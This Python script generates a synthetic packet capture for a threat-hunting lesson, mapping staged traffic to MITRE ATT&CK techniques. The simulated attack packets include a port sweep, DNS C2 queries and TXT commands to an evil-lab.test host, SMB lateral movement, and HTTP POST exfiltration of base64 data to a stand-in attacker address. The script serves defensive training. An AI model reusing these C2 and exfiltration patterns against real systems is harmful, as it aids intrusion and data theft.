#!/usr/bin/env python3
"""
Lesson 8 Lab PCAP Generator — Hypothesis-Driven Threat Hunting & MITRE ATT&CK Mapping
Emmanuel Corels Academy | Threat Hunting & Network Forensics with Wireshark

Generates lesson08_mitre_hunt_lab.pcap (synthetic, self-contained enterprise capture):
- Benign enterprise baseline: normal DNS lookups, internal HTTP GET, TLS ClientHello (updates.ubuntu.com)
- Stage 1 (T1046 - Network Service Discovery): Fast internal TCP SYN sweep from 10.10.20.45
  across ports 22, 80, 135, 445, 3389, 8080 on 10.10.20.10 (with SYN-ACK / RST-ACK responses)
- Stage 2 (T1071.004 - Application Layer Protocol: DNS): High-entropy/encoded subdomain DNS queries
  to c2-telemetry.evil-lab.test returning TXT C2 commands and NXDOMAIN (rcode=3) responses
- Stage 3 (T1021.002 - Remote Services: SMB): Unusual workstation-to-server SMB (tcp.port == 445)
  connection spikes from 10.10.20.45 to 10.10.20.10 and 10.10.20.11 with SMB2 Negotiate traffic
- Stage 4 (T1567 - Exfiltration Over Web Service): Outbound HTTP POST /api/v1/upload carrying
  base64-encoded payload chunks to external IP 198.51.100.77:8080
"""
import struct, socket, os, base64

PCAP_GLOBAL_HDR = struct.pack("<IHHiIII", 0xa1b2c3d4, 2, 4, 0, 0, 65535, 1)

def mac_bytes(m):
    return bytes(int(x, 16) for x in m.split(":"))

def checksum(data):
    if len(data) % 2:
        data += b"\x00"
    s = sum(struct.unpack(f"!{len(data)//2}H", data))
    s = (s >> 16) + (s & 0xffff)
    s += s >> 16
    return (~s) & 0xffff

def eth_ipv4(src_mac, dst_mac, src_ip, dst_ip, proto, payload, ip_id=0x1234):
    total_len = 20 + len(payload)
    hdr0 = struct.pack("!BBHHHBBH4s4s", 0x45, 0, total_len, ip_id, 0x4000, 64, proto, 0,
                       socket.inet_aton(src_ip), socket.inet_aton(dst_ip))
    cs = checksum(hdr0)
    ip_hdr = struct.pack("!BBHHHBBH4s4s", 0x45, 0, total_len, ip_id, 0x4000, 64, proto, cs,
                         socket.inet_aton(src_ip), socket.inet_aton(dst_ip))
    eth = mac_bytes(dst_mac) + mac_bytes(src_mac) + struct.pack("!H", 0x0800)
    return eth + ip_hdr + payload

def udp_seg(src_ip, dst_ip, sport, dport, payload):
    ulen = 8 + len(payload)
    pseudo = struct.pack("!4s4sBBH", socket.inet_aton(src_ip), socket.inet_aton(dst_ip), 0, 17, ulen)
    hdr0 = struct.pack("!HHHH", sport, dport, ulen, 0)
    cs = checksum(pseudo + hdr0 + payload) or 0xffff
    return struct.pack("!HHHH", sport, dport, ulen, cs) + payload

def tcp_seg(src_ip, dst_ip, sport, dport, seq, ack, flags, payload=b"", win=64240):
    hdr0 = struct.pack("!HHIIBBHHH", sport, dport, seq, ack, 0x50, flags, win, 0, 0)
    pseudo = struct.pack("!4s4sBBH", socket.inet_aton(src_ip), socket.inet_aton(dst_ip), 0, 6, len(hdr0) + len(payload))
    cs = checksum(pseudo + hdr0 + payload)
    return struct.pack("!HHIIBBHHH", sport, dport, seq, ack, 0x50, flags, win, cs, 0) + payload

def encode_qname(name):
    out = b""
    for label in name.strip(".").split("."):
        b = label.encode("ascii")
        out += bytes([len(b)]) + b
    return out + b"\x00"

def dns_query(txid, qname, qtype=1):
    hdr = struct.pack("!HHHHHH", txid, 0x0100, 1, 0, 0, 0)
    return hdr + encode_qname(qname) + struct.pack("!HH", qtype, 1)

def dns_resp_a(txid, qname, ip_str):
    hdr = struct.pack("!HHHHHH", txid, 0x8180, 1, 1, 0, 0)
    q = encode_qname(qname) + struct.pack("!HH", 1, 1)
    ans = b"\xc0\x0c" + struct.pack("!HHIH", 1, 1, 300, 4) + socket.inet_aton(ip_str)
    return hdr + q + ans

def dns_resp_txt(txid, qname, txt_str):
    hdr = struct.pack("!HHHHHH", txid, 0x8180, 1, 1, 0, 0)
    q = encode_qname(qname) + struct.pack("!HH", 16, 1)
    tb = txt_str.encode("ascii")
    rdata = bytes([len(tb)]) + tb
    ans = b"\xc0\x0c" + struct.pack("!HHIH", 16, 1, 60, len(rdata)) + rdata
    return hdr + q + ans

def dns_resp_nxdomain(txid, qname, qtype=1):
    hdr = struct.pack("!HHHHHH", txid, 0x8183, 1, 0, 0, 0)
    return hdr + encode_qname(qname) + struct.pack("!HH", qtype, 1)

def tls_client_hello(sni):
    sni_b = sni.encode("ascii")
    sni_entry = struct.pack("!BH", 0, len(sni_b)) + sni_b
    sni_list = struct.pack("!H", len(sni_entry)) + sni_entry
    ext_sni = struct.pack("!HH", 0x0000, len(sni_list)) + sni_list
    exts = struct.pack("!H", len(ext_sni)) + ext_sni
    body = (
        struct.pack("!H", 0x0303) +
        b"\x11" * 32 +
        b"\x00" +
        struct.pack("!HH", 2, 0xc02f) +
        b"\x01\x00" +
        exts
    )
    hs = b"\x01" + struct.pack("!I", len(body))[1:] + body
    return b"\x16\x03\x01" + struct.pack("!H", len(hs)) + hs

def smb2_negotiate_req(msg_id=0):
    smb2_hdr = (
        b"\xfeSMB" +
        struct.pack("<H", 64) +
        struct.pack("<H", 0) +
        struct.pack("<I", 0) +
        struct.pack("<H", 0) +
        struct.pack("<H", 1) +
        struct.pack("<I", 0) +
        struct.pack("<I", 0) +
        struct.pack("<Q", msg_id) +
        struct.pack("<I", 0) +
        struct.pack("<I", 0) +
        struct.pack("<Q", 0) +
        b"\x00" * 16
    )
    body = (
        struct.pack("<HHHHI", 36, 2, 1, 0, 0) +
        b"\xaa" * 16 +
        struct.pack("<Q", 0) +
        struct.pack("<HH", 0x0202, 0x0210)
    )
    pdu = smb2_hdr + body
    return b"\x00" + struct.pack("!I", len(pdu))[1:] + pdu

def smb2_negotiate_resp(msg_id=0):
    smb2_hdr = (
        b"\xfeSMB" +
        struct.pack("<H", 64) +
        struct.pack("<H", 0) +
        struct.pack("<I", 0) +
        struct.pack("<H", 0) +
        struct.pack("<H", 1) +
        struct.pack("<I", 1) +
        struct.pack("<I", 0) +
        struct.pack("<Q", msg_id) +
        struct.pack("<I", 0) +
        struct.pack("<I", 0) +
        struct.pack("<Q", 0) +
        b"\x00" * 16
    )
    body = (
        struct.pack("<HHHH", 65, 1, 0x0210, 0) +
        b"\xbb" * 16 +
        struct.pack("<IIII", 0, 65536, 65536, 65536) +
        struct.pack("<QQ", 0, 0) +
        struct.pack("<HHI", 128, 0, 0)
    )
    pdu = smb2_hdr + body
    return b"\x00" + struct.pack("!I", len(pdu))[1:] + pdu

def build_pcap(out_path):
    pkts = []
    t_base = 1766210400.0
    ip_id = 0x2000

    MACS = {
        "10.10.20.45": "00:50:56:aa:10:45",
        "10.10.20.21": "00:50:56:aa:10:21",
        "10.10.20.22": "00:50:56:aa:10:22",
        "10.10.20.10": "00:50:56:bb:20:10",
        "10.10.20.11": "00:50:56:bb:20:11",
        "10.10.20.53": "00:50:56:bb:20:53",
        "10.10.20.80": "00:50:56:bb:20:80",
        "gw":          "00:50:56:ff:00:01",
    }

    def mac_for(ip):
        return MACS.get(ip, MACS["gw"])

    def add_udp(dt, src, dst, sport, dport, payload):
        nonlocal ip_id
        ip_id += 1
        frame = eth_ipv4(mac_for(src), mac_for(dst), src, dst, 17, udp_seg(src, dst, sport, dport, payload), ip_id)
        pkts.append((t_base + dt, frame))

    def add_tcp(dt, src, dst, sport, dport, seq, ack, flags, payload=b""):
        nonlocal ip_id
        ip_id += 1
        frame = eth_ipv4(mac_for(src), mac_for(dst), src, dst, 6, tcp_seg(src, dst, sport, dport, seq, ack, flags, payload), ip_id)
        pkts.append((t_base + dt, frame))

    SYN, SYNACK, ACK, PSHACK, RSTACK = 0x02, 0x12, 0x10, 0x18, 0x14

    # ---- Benign Enterprise Noise Block 1 ----
    add_udp(0.10, "10.10.20.21", "10.10.20.53", 51001, 53, dns_query(0x1001, "intranet.corp.test"))
    add_udp(0.12, "10.10.20.53", "10.10.20.21", 53, 51001, dns_resp_a(0x1001, "intranet.corp.test", "10.10.20.80"))
    add_tcp(0.40, "10.10.20.21", "10.10.20.80", 52100, 80, 1000, 0, SYN)
    add_tcp(0.42, "10.10.20.80", "10.10.20.21", 80, 52100, 2000, 1001, SYNACK)
    add_tcp(0.43, "10.10.20.21", "10.10.20.80", 52100, 80, 1001, 2001, ACK)
    req1 = b"GET /index.html HTTP/1.1\r\nHost: intranet.corp.test\r\nUser-Agent: Mozilla/5.0\r\n\r\n"
    add_tcp(0.45, "10.10.20.21", "10.10.20.80", 52100, 80, 1001, 2001, PSHACK, req1)
    resp1 = b"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: 29\r\n\r\n<h1>Corp Intranet Portal</h1>"
    add_tcp(0.49, "10.10.20.80", "10.10.20.21", 80, 52100, 2001, 1001 + len(req1), PSHACK, resp1)

    add_udp(1.50, "10.10.20.22", "10.10.20.53", 51002, 53, dns_query(0x1002, "updates.ubuntu.com"))
    add_udp(1.53, "10.10.20.53", "10.10.20.22", 53, 51002, dns_resp_a(0x1002, "updates.ubuntu.com", "91.189.91.81"))
    add_tcp(1.80, "10.10.20.22", "91.189.91.81", 53400, 443, 3000, 0, SYN)
    add_tcp(1.84, "91.189.91.81", "10.10.20.22", 443, 53400, 4000, 3001, SYNACK)
    add_tcp(1.85, "10.10.20.22", "91.189.91.81", 53400, 443, 3001, 4001, ACK)
    add_tcp(1.88, "10.10.20.22", "91.189.91.81", 53400, 443, 3001, 4001, PSHACK, tls_client_hello("updates.ubuntu.com"))

    # STAGE 1 — MITRE ATT&CK T1046: Discovery / Network Service Discovery
    scan_ports = [(22, True), (80, False), (135, True), (445, True), (3389, False), (8080, False)]
    t = 4.20
    for idx, (port, is_open) in enumerate(scan_ports):
        sport = 49200 + idx
        add_tcp(t, "10.10.20.45", "10.10.20.10", sport, port, 10000 + idx * 100, 0, SYN)
        if is_open:
            add_tcp(t + 0.015, "10.10.20.10", "10.10.20.45", port, sport, 20000 + idx * 100, 10001 + idx * 100, SYNACK)
            add_tcp(t + 0.025, "10.10.20.45", "10.10.20.10", sport, port, 10001 + idx * 100, 20001 + idx * 100, 0x04)
        else:
            add_tcp(t + 0.012, "10.10.20.10", "10.10.20.45", port, sport, 0, 10001 + idx * 100, RSTACK)
        t += 0.06

    # Benign DNS noise
    add_udp(7.10, "10.10.20.21", "10.10.20.53", 51003, 53, dns_query(0x1003, "portal.ecacademy.test"))
    add_udp(7.13, "10.10.20.53", "10.10.20.21", 53, 51003, dns_resp_a(0x1003, "portal.ecacademy.test", "10.10.20.80"))

    # STAGE 2 — MITRE ATT&CK T1071.004: C2 / Application Layer Protocol: DNS
    c2_queries = [
        (9.10,  0x2001, "7f9a3c2e1b8d4f0a.c2-telemetry.evil-lab.test", 16, "txt", "cmd=enum_smb;targets=10.10.20.10,10.10.20.11"),
        (11.40, 0x2002, "9c4e8a1f6d2b7e3c.c2-telemetry.evil-lab.test", 16, "txt", "cmd=stage_dump;dest=198.51.100.77:8080"),
        (13.80, 0x2003, "a4b9e2d7f1c83a5e.c2-telemetry.evil-lab.test", 1,  "nx",  None),
        (15.95, 0x2004, "e8d1c5b3a7f24e91.c2-telemetry.evil-lab.test", 1,  "nx",  None),
    ]
    for idx, (dt, txid, qname, qtype, mode, payload_txt) in enumerate(c2_queries):
        sp = 54010 + idx
        add_udp(dt, "10.10.20.45", "10.10.20.53", sp, 53, dns_query(txid, qname, qtype))
        if mode == "txt":
            add_udp(dt + 0.04, "10.10.20.53", "10.10.20.45", 53, sp, dns_resp_txt(txid, qname, payload_txt))
        else:
            add_udp(dt + 0.04, "10.10.20.53", "10.10.20.45", 53, sp, dns_resp_nxdomain(txid, qname, qtype))

    # Benign DNS noise
    add_udp(18.20, "10.10.20.22", "10.10.20.53", 51004, 53, dns_query(0x1004, "ntp.ubuntu.com"))
    add_udp(18.23, "10.10.20.53", "10.10.20.22", 53, 51004, dns_resp_a(0x1004, "ntp.ubuntu.com", "91.189.91.157"))

    # STAGE 3 — MITRE ATT&CK T1021.002: Lateral Movement / Remote Services: SMB
    smb_sessions = [
        (20.10, "10.10.20.10", 55101, 30000, 40000),
        (21.40, "10.10.20.11", 55102, 31000, 41000),
        (22.65, "10.10.20.10", 55103, 32000, 42000),
    ]
    for s_idx, (dt, dst_srv, sp, cseq, sseq) in enumerate(smb_sessions):
        add_tcp(dt,        "10.10.20.45", dst_srv, sp, 445, cseq, 0, SYN)
        add_tcp(dt + 0.02, dst_srv, "10.10.20.45", 445, sp, sseq, cseq + 1, SYNACK)
        add_tcp(dt + 0.03, "10.10.20.45", dst_srv, sp, 445, cseq + 1, sseq + 1, ACK)
        neg_req = smb2_negotiate_req(s_idx)
        neg_rsp = smb2_negotiate_resp(s_idx)
        add_tcp(dt + 0.05, "10.10.20.45", dst_srv, sp, 445, cseq + 1, sseq + 1, PSHACK, neg_req)
        add_tcp(dt + 0.08, dst_srv, "10.10.20.45", 445, sp, sseq + 1, cseq + 1 + len(neg_req), PSHACK, neg_rsp)

    # Benign HTTP GET
    add_tcp(25.10, "10.10.20.21", "10.10.20.80", 52105, 80, 5000, 0, SYN)
    add_tcp(25.12, "10.10.20.80", "10.10.20.21", 80, 52105, 6000, 5001, SYNACK)
    add_tcp(25.13, "10.10.20.21", "10.10.20.80", 52105, 80, 5001, 6001, ACK)
    req2 = b"GET /status.json HTTP/1.1\r\nHost: intranet.corp.test\r\nUser-Agent: curl/8.5.0\r\n\r\n"
    add_tcp(25.15, "10.10.20.21", "10.10.20.80", 52105, 80, 5001, 6001, PSHACK, req2)
    resp2 = b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 15\r\n\r\n{\"health\":\"ok\"}"
    add_tcp(25.19, "10.10.20.80", "10.10.20.21", 80, 52105, 6001, 5001 + len(req2), PSHACK, resp2)

    # STAGE 4 — MITRE ATT&CK T1567: Exfiltration / Exfiltration Over Web Service
    exfil_chunks = [
        (28.00, 56201, 70000, 80000, "chunk=1&data=" + base64.b64encode(b"SYNTHETIC_LAB_DATA:finance_q4_summary_part1").decode()),
        (31.20, 56202, 71000, 81000, "chunk=2&data=" + base64.b64encode(b"SYNTHETIC_LAB_DATA:hr_backup_index_part2").decode()),
    ]
    for dt, sp, cseq, sseq, body_str in exfil_chunks:
        body_b = body_str.encode("ascii")
        http_req = (
            f"POST /api/v1/upload HTTP/1.1\r\n"
            f"Host: drop.evil-lab.test:8080\r\n"
            f"User-Agent: python-requests/2.31.0\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: {len(body_b)}\r\n\r\n"
        ).encode("ascii") + body_b
        http_rsp = b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 21\r\n\r\n{\"status\":\"received\"}"

        add_tcp(dt,        "10.10.20.45", "198.51.100.77", sp, 8080, cseq, 0, SYN)
        add_tcp(dt + 0.03, "198.51.100.77", "10.10.20.45", 8080, sp, sseq, cseq + 1, SYNACK)
        add_tcp(dt + 0.04, "10.10.20.45", "198.51.100.77", sp, 8080, cseq + 1, sseq + 1, ACK)
        add_tcp(dt + 0.06, "10.10.20.45", "198.51.100.77", sp, 8080, cseq + 1, sseq + 1, PSHACK, http_req)
        add_tcp(dt + 0.11, "198.51.100.77", "10.10.20.45", 8080, sp, sseq + 1, cseq + 1 + len(http_req), PSHACK, http_rsp)

    pkts.sort(key=lambda x: x[0])
    with open(out_path, "wb") as f:
        f.write(PCAP_GLOBAL_HDR)
        for ts, frame in pkts:
            sec = int(ts)
            usec = int(round((ts - sec) * 1_000_000))
            f.write(struct.pack("<IIII", sec, usec, len(frame), len(frame)))
            f.write(frame)
    print(f"Wrote {len(pkts)} packets to {out_path} ({os.path.getsize(out_path)} bytes)")

if __name__ == "__main__":
    here = os.path.dirname(os.path.abspath(__file__))
    build_pcap(os.path.join(here, "lesson08_mitre_hunt_lab.pcap"))
